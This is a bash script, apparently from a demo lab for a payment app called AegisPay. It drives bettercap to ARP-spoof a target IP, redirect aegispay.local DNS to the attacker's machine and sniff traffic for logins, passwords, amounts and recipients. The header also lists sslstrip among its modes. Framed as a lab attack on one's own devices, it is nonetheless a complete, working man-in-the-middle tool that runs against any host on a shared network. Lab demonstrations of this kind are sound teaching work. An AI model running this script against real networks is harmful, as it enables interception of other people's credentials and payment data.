#!/bin/bash
# ============================================================
# AegisPay Demo - ARP Spoofing Attack
# ============================================================
# This script launches an ARP spoofing + DNS spoofing attack
# from the Kali VM against the demo target (your laptop running
# AegisPay or your phone connected to the same network).
#
# REQUIREMENTS:
#   - Kali Linux (or Ubuntu with bettercap installed)
#   - Same WiFi network as the target
#   - sudo privileges
#
# USAGE:
#   sudo ./arp_spoof.sh <target_ip> <interface>
#
# EXAMPLE:
#   sudo ./arp_spoof.sh 192.168.1.42 wlan0
# ============================================================

set -e

if [ "$EUID" -ne 0 ]; then
    echo "[!] This script must be run as root (sudo)"
    exit 1
fi

TARGET_IP="${1:-}"
IFACE="${2:-wlan0}"

if [ -z "$TARGET_IP" ]; then
    echo "Usage: sudo $0 <target_ip> [interface]"
    echo "Example: sudo $0 192.168.1.42 wlan0"
    exit 1
fi

# Check bettercap is installed
if ! command -v bettercap &> /dev/null; then
    echo "[!] bettercap not found. Install with:"
    echo "    sudo apt update && sudo apt install -y bettercap"
    exit 1
fi

echo ""
echo "============================================================"
echo " AegisPay Attack Lab - ARP+DNS Spoofing"
echo "============================================================"
echo " Target:    $TARGET_IP"
echo " Interface: $IFACE"
echo " Mode:      ARP spoof + DNS spoof + sslstrip"
echo "============================================================"
echo ""

# Build the bettercap caplet inline.
# DNS spoof rules: redirect aegispay.local to attacker IP.
ATTACKER_IP=$(ip -4 addr show "$IFACE" | grep -oP '(?<=inet\s)\d+(\.\d+){3}' | head -1)

cat > /tmp/aegispay_attack.cap <<EOF
# AegisPay Attack Caplet
set arp.spoof.targets $TARGET_IP
set arp.spoof.fullduplex true
set dns.spoof.domains aegispay.local, *.aegispay.local
set dns.spoof.address $ATTACKER_IP
set net.sniff.regexp .*(login|password|username|amount|recipient).*

net.probe on
net.recon on
arp.spoof on
dns.spoof on
net.sniff on
EOF

echo "[+] Attacker IP detected: $ATTACKER_IP"
echo "[+] Launching bettercap... (Ctrl+C to stop)"
echo ""

bettercap -iface "$IFACE" -caplet /tmp/aegispay_attack.cap
